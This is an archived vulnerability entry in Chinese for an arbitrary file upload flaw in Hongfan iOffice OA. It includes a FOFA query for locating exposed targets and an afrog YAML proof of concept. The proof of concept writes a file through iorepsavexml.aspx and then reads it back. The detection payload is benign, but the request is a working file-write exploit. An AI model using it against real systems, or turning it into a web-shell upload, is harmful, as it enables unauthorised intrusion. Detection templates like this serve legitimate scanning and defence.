---
title: 'hongfan-oa-iorepsavexml-file-upload: 红帆OA iorepsavexml.aspx 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 红帆
product: hongfan-oa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongfan-oa-iorepsavexml-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/zcoVfTiliLXgOnZRmKQr104wUffJbgDeFOXLWGZt7hvrmMszkFwhONmQhNSbG8oMdqeInfJHLOfm3NKRZnoVfkHPFu9KHjO-vHK_GiV4qhezkYZibXAugYyik2WQYl_AP0Q
references:
- https://github.com/zan8in/pocwiki/blob/main/%E7%BA%A2%E5%B8%86OA_iorepsavexml.aspx_%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/jjjj1029056414/article/details/135182517
- https://cn-sec.com/archives/2318618.html
- http://www.aqtd.com/nd.jsp?fromColId=-1&id=5537&_ngc=-1
- https://cn-sec.com/archives/2276969.html
- https://cn-sec.com/archives/2267532.html
- https://devpress.csdn.net/v1/article/detail/137747979
- https://github.com/Co5mos/nuclei-tps/blob/main/README.md
- https://cn-sec.com/archives/2255911.html
- https://github.com/ahisec/nuclei-tps/
- https://www.ddpoc.com/DVB-2023-5349.html
- https://blog.csdn.net/2401_83974370/article/details/137747979
- https://github.com/D2550/ioffice_exp
- https://github.com/xingchennb/POC-/blob/main/%E7%BA%A2%E5%B8%86OA%20iorepsavexml.aspx%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# hongfan-oa-iorepsavexml-file-upload: 红帆OA iorepsavexml.aspx 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zcoVfTiliLXgOnZRmKQr104wUffJbgDeFOXLWGZt7hvrmMszkFwhONmQhNSbG8oMdqeInfJHLOfm3NKRZnoVfkHPFu9KHjO-vHK_GiV4qhezkYZibXAugYyik2WQYl_AP0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hongfan-oa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="红帆-ioffice"

## PoC

```yaml
id: hongfan-oa-iorepsavexml-file-upload

info:
  name: 红帆OA iorepsavexml.aspx 任意文件上传
  author: Observer
  severity: critical
  verified: true
  description: |-
    fofa: app="红帆-ioffice"
  reference:
    - https://github.com/FridaZhbk/pocscan/blob/ee0c74e68ec95b82a4e4ebcdb961d6ed18a44b77/%E7%BA%A2%E5%B8%86/oa%E7%BA%A2%E5%B8%86ioAssistance.asmx%E6%B3%A8%E5%85%A5RCE.py#L47
  tags: hongfan,oa,rce
  created: 2023/06/25

set:
  randstr: randomLowercase(10)
  randbody: randomLowercase(32)
rules:
  r0:
    request:
      method: POST
      path: /iOffice/prg/set/report/iorepsavexml.aspx?key=writefile&filename={{randstr}}.txt&filepath=/upfiles/rep/pic/
      body: |
        {{randbody}}
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /iOffice/upfiles/rep/pic/{{randstr}}.txt
    expression: response.status == 200  && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_hongfan-oa-iorepsavexml-file-upload-红帆oa-iorepsavexml-aspx-任意文件上传.yaml`](../../pocs/2025/2025_hongfan-oa-iorepsavexml-file-upload-红帆oa-iorepsavexml-aspx-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongfan-oa-iorepsavexml-file-upload.yaml
- https://github.com/zan8in/pocwiki/blob/main/%E7%BA%A2%E5%B8%86OA_iorepsavexml.aspx_%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/jjjj1029056414/article/details/135182517
- https://cn-sec.com/archives/2318618.html
- http://www.aqtd.com/nd.jsp?fromColId=-1&id=5537&_ngc=-1
- https://cn-sec.com/archives/2276969.html
- https://cn-sec.com/archives/2267532.html
- https://devpress.csdn.net/v1/article/detail/137747979
- https://github.com/Co5mos/nuclei-tps/blob/main/README.md
- https://cn-sec.com/archives/2255911.html
- https://github.com/ahisec/nuclei-tps/
- https://www.ddpoc.com/DVB-2023-5349.html
- https://blog.csdn.net/2401_83974370/article/details/137747979
- https://github.com/D2550/ioffice_exp
- https://github.com/xingchennb/POC-/blob/main/%E7%BA%A2%E5%B8%86OA%20iorepsavexml.aspx%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
